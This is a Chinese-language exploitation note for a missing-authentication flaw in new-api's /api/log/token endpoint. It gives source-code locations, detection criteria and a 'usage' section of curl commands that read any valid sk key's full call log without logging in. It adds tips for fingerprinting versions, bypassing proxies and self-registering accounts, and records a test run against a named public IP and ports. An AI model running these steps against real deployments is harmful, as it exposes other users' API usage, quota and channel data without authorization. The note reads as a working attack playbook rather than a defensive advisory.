# new-api /api/log/token 漏挂鉴权 → 匿名按 sk key 读调用流水

## 判定（三条同时成立才算数）
1) 匿名 GET `/api/log/token` 返回 `200` + `{"data":[],"message":"","success":true}`（空 key 也 200，长度约 39B）
2) 同组兄弟 `/api/log/self`、`/api/user/self` 匿名恒 `401/88B`「无权进行此操作，未登录且未提供 access token」→ 排除全站放行
3) 随机路径 `/api/log/zzz_xxx` 恒 `404/112-116B`「Invalid URL」→ 排除未注册回落

代际对照：0.6.0-rc.9 同路径已修复为 `401/48B {"message":"Token not provided"}`。

## 源码定位（v0.9.5 实拉确认）
`router/api-router.go` L188-203：`logRoute` 组下 `/`、`/self`、`/stat`、`/search` 都带 AdminAuth/UserAuth，但末尾
```go
logRoute.Use(middleware.CORS())   // 只有 CORS
{ logRoute.GET("/token", controller.GetLogByKey) }   // 裸注册
```
`controller/log.go` L84-99 把 `c.Query("key")` 直接下传；`model/log.go` L64-76：
```go
err = LOG_DB.Joins("left join tokens on tokens.id = logs.token_id").
            Where("tokens.key = ?", strings.TrimPrefix(key,"sk-")).Find(&logs).Error
```
⇒ **无 user_id 归属过滤、无分页、全量返回**。任意匿名者持任一有效 sk key 即可读该 key 完整调用流水（模型名/tokens/额度/时间序列/channel）。

## 用法
```bash
# 1) 确认漏挂
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}]\n' "http://T:PORT/api/log/token"
# 2) 兄弟路由对照（应 401/88B）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "http://T:PORT/api/log/self"
# 3) 拿任意一个有效 sk 读流水
curl -sS --noproxy '*' -G --data-urlencode "key=sk-xxxx" "http://T:PORT/api/log/token"
# 4) 代际判定
curl -sS --noproxy '*' "http://T:PORT/api/status" | grep -o '"version":"[^"]*"'
```

## 坑
- 必须 `--noproxy '*'` 直连源站，否则拿到出口代理页面结论全错。
- 空 key 也回 200/39B ⇒ **空库与「有库但 key 错」不可区分**，不能凭一次空数组判断"无洞"，要结合版本+兄弟路由分叉。
- 同 IP 多端口常是**独立实例与独立库**：本任务 3066 自建 key 在 3039/3059 同样空数组，说明跨实例不通用；别拿 A 实例的 key 判断 B 实例有没有数据。
- 低版本（0.4.0）注册可能关闭，`POST /api/user/register` 回「管理员关闭了新用户注册」；v0.9.5 若开着注册（`/api/status` 里 `register_enabled=true`、`turnstile_check=false`）可直接自助建号。

## 本环境实测
2026-11-10，185.150.189.65:3039/3059/3066 三实例步骤 1-3 全部成立，步骤 4 取到空数组（空库），未读出他人数据；443 与 3033（0.6.0-rc.9）已修复 401/48B。